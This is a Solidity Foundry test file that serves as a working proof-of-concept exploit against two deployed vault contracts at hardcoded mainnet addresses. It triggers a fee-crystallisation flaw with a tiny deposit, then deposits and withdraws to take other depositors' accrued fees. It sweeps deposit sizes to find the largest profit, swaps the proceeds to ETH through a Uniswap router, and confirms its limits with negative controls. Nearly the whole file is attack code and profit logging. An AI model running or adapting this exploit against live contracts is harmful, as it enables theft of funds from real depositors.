// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20F {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function withdraw(uint256) external;
}
interface IOldVaultF {
    function deposit(uint256, uint256, uint256) external;
    function withdraw(uint256) external;
    function getTotalAmounts() external view returns (uint256, uint256);
    function getBalancedAmount(uint256, uint256) external view returns (uint256, uint256, uint256);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}
interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}
contract ContractDepositor {
    function go(address vault, uint256 a0, uint256 a1) external {
        IOldVaultF(vault).deposit(a0, a1, 0);
    }
}

contract EX55FinalTest is Test {
    IOldVaultF constant V1 = IOldVaultF(0xDba8d7Fd59a1406A5F101680230802B131c56aED);
    IOldVaultF constant V2 = IOldVaultF(0x49bA6F7E2C6eeEB6b8aFeBFa9333d23223592Af8);
    IERC20F constant USDC = IERC20F(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20F constant WETH = IERC20F(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC20F constant WBTC = IERC20F(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);
    ISwapRouter02 constant ROUTER = ISwapRouter02(0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45);
    uint256 constant ETH_USD_1E18 = 1483598444171695886144; // 1483.598444 USD/ETH from Uni V3 USDC/WETH slot0 at 26682521
    uint256 constant WBTC_USD_1E18 = 45060006877909549865307; // 45060.006878 USD/WBTC from Uni V3 WBTC/WETH slot0 at 26682521

    function _logDeltas(address att, uint256 u0, uint256 w0, uint256 b0, string memory tag, uint256 gasUsed) internal {
        int256 du = int256(USDC.balanceOf(att)) - int256(u0);
        int256 dw = int256(WETH.balanceOf(att)) - int256(w0);
        int256 db = int256(WBTC.balanceOf(att)) - int256(b0);
        int256 usd = du * 1e12 + (dw * int256(ETH_USD_1E18)) / 1e18 + (db * 1e10 * int256(WBTC_USD_1E18)) / 1e18;
        emit log_named_string("tag", tag);
        emit log_named_int("du_usdc6", du);
        emit log_named_int("dw_weth18", dw);
        emit log_named_int("db_wbtc8", db);
        emit log_named_int("profit_usd_1e18", usd);
        emit log_named_uint("seq_gas", gasUsed);
    }

    function _combined(address att, uint256 x) internal returns (int256 du, int256 dw, int256 db, uint256 gasUsed) {
        uint256 u0 = USDC.balanceOf(att);
        uint256 w0 = WETH.balanceOf(att);
        uint256 b0 = WBTC.balanceOf(att);
        vm.startPrank(att, att);
        uint256 g0 = gasleft();
        WETH.approve(address(V1), type(uint256).max);
        WETH.approve(address(V2), type(uint256).max);
        V1.deposit(0, 1e6, 0);
        V1.deposit(0, x, 0);
        V1.withdraw(V1.balanceOf(att));
        V2.deposit(0, 1e6, 0);
        V2.deposit(0, x, 0);
        V2.withdraw(V2.balanceOf(att));
        gasUsed = g0 - gasleft();
        vm.stopPrank();
        du = int256(USDC.balanceOf(att)) - int256(u0);
        dw = int256(WETH.balanceOf(att)) - int256(w0);
        db = int256(WBTC.balanceOf(att)) - int256(b0);
    }

    function test_live_state_and_hashes() public {
        (uint256 a0, uint256 a1) = V1.getTotalAmounts();
        emit log_named_uint("v1_total0", a0);
        emit log_named_uint("v1_total1", a1);
        emit log_named_uint("v1_supply", V1.totalSupply());
        emit log_named_uint("v1_code_bytes", address(V1).code.length);
        emit log_named_bytes32("v1_codehash", address(V1).codehash);
        (a0, a1) = V2.getTotalAmounts();
        emit log_named_uint("v2_total0", a0);
        emit log_named_uint("v2_total1", a1);
        emit log_named_uint("v2_supply", V2.totalSupply());
        emit log_named_uint("v2_code_bytes", address(V2).code.length);
        emit log_named_bytes32("v2_codehash", address(V2).codehash);
        emit log_named_bytes32("unused", bytes32(0));
    }

    function test_combined_size_sweep() public {
        uint256[7] memory xs = [uint256(0.01 ether), 0.05 ether, 0.1 ether, 0.2 ether, 0.25 ether, 0.3 ether, 0.33 ether];
        for (uint256 i = 0; i < xs.length; i++) {
            uint256 snap = vm.snapshotState();
            address att = address(uint160(0x5100 + i));
            deal(address(WETH), att, xs[i] + 0.000001 ether);
            (int256 du, int256 dw, int256 db, uint256 g) = _combined(att, xs[i]);
            int256 usd = du * 1e12 + (dw * int256(ETH_USD_1E18)) / 1e18 + (db * 1e10 * int256(WBTC_USD_1E18)) / 1e18;
            string memory tag = string.concat("x_weth_wei_", vm.toString(xs[i]));
            emit log_named_string("tag", tag);
            emit log_named_int("du_usdc6", du);
            emit log_named_int("dw_weth18", dw);
            emit log_named_int("db_wbtc8", db);
            emit log_named_int("profit_usd_1e18", usd);
            emit log_named_uint("seq_gas", g);
            vm.revertToState(snap);
        }
    }

    function test_combined_0_33_with_exit_to_eth() public {
        address att = address(0x7777);
        uint256 x = 0.33 ether;
        deal(address(WETH), att, x + 0.000001 ether);
        uint256 u0 = USDC.balanceOf(att);
        uint256 w0 = WETH.balanceOf(att);
        uint256 b0 = WBTC.balanceOf(att);
        vm.startPrank(att, att);
        uint256 g0 = gasleft();
        WETH.approve(address(V1), type(uint256).max);
        WETH.approve(address(V2), type(uint256).max);
        V1.deposit(0, 1e6, 0);
        V1.deposit(0, x, 0);
        uint256 sh1 = V1.balanceOf(att);
        V1.withdraw(sh1);
        V2.deposit(0, 1e6, 0);
        V2.deposit(0, x, 0);
        uint256 sh2 = V2.balanceOf(att);
        V2.withdraw(sh2);
        uint256 gExploit = g0 - gasleft();
        int256 du = int256(USDC.balanceOf(att)) - int256(u0);
        int256 dw = int256(WETH.balanceOf(att)) - int256(w0);
        int256 db = int256(WBTC.balanceOf(att)) - int256(b0);
        emit log_named_uint("exploit_gas_incl_2_approvals", gExploit);
        emit log_named_int("gross_du_usdc6", du);
        emit log_named_int("gross_dw_weth18", dw);
        emit log_named_int("gross_db_wbtc8", db);
        emit log_named_uint("shares_v1", sh1);
        emit log_named_uint("shares_v2", sh2);
        // Exit: swap all USDC and WBTC to WETH, unwrap all WETH to ETH
        uint256 g1 = gasleft();
        USDC.approve(address(ROUTER), type(uint256).max);
        WBTC.approve(address(ROUTER), type(uint256).max);
        _swapAll(address(USDC), att);
        _swapAll(address(WBTC), att);
        uint256 wethOut = WETH.balanceOf(att);
        WETH.withdraw(wethOut);
        uint256 gExit = g1 - gasleft();
        vm.stopPrank();
        uint256 finalEth = att.balance;
        uint256 principalEth = (x + 0.000001 ether);
        int256 ethProfit = int256(finalEth) - int256(principalEth);
        int256 usdProfit = (ethProfit * int256(ETH_USD_1E18)) / 1e18;
        emit log_named_uint("exit_gas", gExit);
        emit log_named_uint("final_eth_wei", finalEth);
        emit log_named_uint("weth_received_and_unwrapped", wethOut);
        emit log_named_int("net_eth_profit_after_swap_wei", ethProfit);
        emit log_named_int("net_usd_profit_after_swap_1e18", usdProfit);
    }

    function test_negative_controls() public {
        // 1) Contract caller rejected by tx.origin == msg.sender gate
        ContractDepositor c = new ContractDepositor();
        vm.deal(address(c), 1 ether);
        vm.prank(address(c), address(0xBEEF));
        vm.expectRevert();
        c.go(address(V1), 0, 1e6);
        emit log_named_string("neg_contract_caller", "reverted");

        // 2) Deposit+withdraw without touching position: no crystallization, no profit
        uint256 snap = vm.snapshotState();
        address att = address(0xBAD1);
        deal(address(WETH), att, 2 ether);
        uint256 u0 = USDC.balanceOf(att);
        uint256 w0 = WETH.balanceOf(att);
        vm.startPrank(att, att);
        WETH.approve(address(V1), type(uint256).max);
        V1.deposit(0, 0.1 ether, 0);
        V1.withdraw(V1.balanceOf(att));
        vm.stopPrank();
        emit log_named_int("neg_no_trigger_du", int256(USDC.balanceOf(att)) - int256(u0));
        emit log_named_int("neg_no_trigger_dw", int256(WETH.balanceOf(att)) - int256(w0));
        vm.revertToState(snap);

        // 3) Trigger only (crystallize hidden fees) then withdraw: cannot capture others' fees without deposit
        snap = vm.snapshotState();
        att = address(0xBAD2);
        deal(address(WETH), att, 2 ether);
        u0 = USDC.balanceOf(att);
        w0 = WETH.balanceOf(att);
        vm.startPrank(att, att);
        WETH.approve(address(V1), type(uint256).max);
        V1.deposit(0, 1e6, 0);
        V1.withdraw(V1.balanceOf(att));
        vm.stopPrank();
        emit log_named_int("neg_trigger_only_du", int256(USDC.balanceOf(att)) - int256(u0));
        emit log_named_int("neg_trigger_only_dw", int256(WETH.balanceOf(att)) - int256(w0));
        vm.revertToState(snap);

        // 4) Repeat after full exploit on V1: second round trip loses money
        snap = vm.snapshotState();
        att = address(0xBAD3);
        deal(address(WETH), att, 2 ether);
        vm.startPrank(att, att);
        WETH.approve(address(V1), type(uint256).max);
        V1.deposit(0, 1e6, 0);
        V1.deposit(0, 0.1 ether, 0);
        V1.withdraw(V1.balanceOf(att));
        w0 = WETH.balanceOf(att);
        V1.deposit(0, 1e6, 0);
        V1.deposit(0, 0.1 ether, 0);
        V1.withdraw(V1.balanceOf(att));
        vm.stopPrank();
        emit log_named_int("neg_repeat_v1_dw", int256(WETH.balanceOf(att)) - int256(w0));
        vm.revertToState(snap);
    }

    function _swapAll(address token, address to) internal {
        uint256 bal = IERC20F(token).balanceOf(to);
        if (bal == 0) return;
        ROUTER.exactInputSingle(ISwapRouter02.ExactInputSingleParams({
            tokenIn: token, tokenOut: address(WETH), fee: 500,
            recipient: to, amountIn: bal, amountOutMinimum: 0, sqrtPriceLimitX96: 0
        }));
    }
}
